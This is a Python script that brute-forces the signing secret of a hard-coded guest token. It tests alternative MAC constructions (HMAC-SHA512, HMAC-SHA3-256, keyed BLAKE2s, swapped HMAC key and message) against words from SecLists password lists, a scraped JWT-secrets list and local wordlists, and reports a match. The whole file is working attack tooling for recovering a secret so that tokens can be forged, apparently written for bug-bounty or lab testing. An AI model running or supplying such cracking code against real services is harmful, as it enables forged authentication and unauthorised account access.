#!/usr/bin/env python3
"""Test alternative MAC constructions for the guest token signature:
  - HMAC-SHA512(SECRET, msg)[:32]
  - HMAC-SHA3-256(SECRET, msg)
  - blake2s(msg, key=SECRET)  (key <= 32 bytes)
  - HMAC-SHA256(key=msg, msg=SECRET)   [payload as key, secret as message]
  - HMAC-SHA256(SECRET, msg) with SECRET = sha256(word).digest() (redundant w/ keyderive)
for wordlist candidates (word itself and sha256-hex forms).
"""
import sys, base64, hashlib, hmac, time, os

TOK = "eyJ0eXAiOiJndWVzdCIsInN1YiI6Imd1ZXN0LTYzZDhiYTI0IiwiaWF0IjoxNzk4MzIyNTMyfQ.fJqRYQ43DwKJdygCfh7iKkKEkf2oXvBVtB_8LE0px5o"
P64, S64 = TOK.split(".")
P = base64.urlsafe_b64decode(P64 + "==")
SIG = base64.urlsafe_b64decode(S64 + "==")
MSGS = {"P": P, "pb64": P64.encode()}

def check_word(w):
    ks = [w]
    h = hashlib.sha256(w).digest()
    ks.append(h); ks.append(h.hex().encode())
    for k in ks:
        for mn, m in MSGS.items():
            if hmac.new(k, m, hashlib.sha512).digest()[:32] == SIG:
                return ("hmac512[:32]", k[:40], mn)
            try:
                if hmac.new(k, m, hashlib.sha3_256).digest() == SIG:
                    return ("hmac_sha3_256", k[:40], mn)
            except Exception:
                pass
            if len(k) <= 32 and hashlib.blake2s(m, key=k).digest() == SIG:
                return ("blake2s_keyed", k[:40], mn)
            # payload as HMAC key, candidate as message
            if hmac.new(m, k, hashlib.sha256).digest() == SIG:
                return ("hmac_payloadkey", k[:40], mn)
    return None

def run(path, limit=None):
    n = 0; t0 = time.time(); hit = None
    try:
        with open(path, 'rb') as f:
            for line in f:
                w = line.rstrip(b'\r\n')
                if not w or len(w) > 128: continue
                n += 1
                r = check_word(w)
                if r:
                    hit = (w, r); print("HIT", path, w, r, flush=True); break
                if limit and n >= limit: break
    except Exception as e:
        print("ERR", path, e, flush=True)
    dt = time.time() - t0
    print(f"[{os.path.basename(path)}] tested {n} in {dt:.1f}s ({n/max(dt,1e-9):.0f}/s) hit={hit}", flush=True)
    return hit

if __name__ == '__main__':
    paths = sys.argv[1:] or [
        '/home/thinh/.local/share/seclists/Passwords/Common-Credentials/100k-most-used-passwords-NCSC.txt',
        '/home/thinh/.local/share/seclists/Passwords/scraped-JWT-secrets.txt',
        '/tmp/bb_custom.wl',
        '/usr/share/dict/words',
        '/tmp/bb_text.wl',
    ]
    for p in paths:
        if not os.path.exists(p): print("missing", p); continue
        h = run(p)
        if h: break
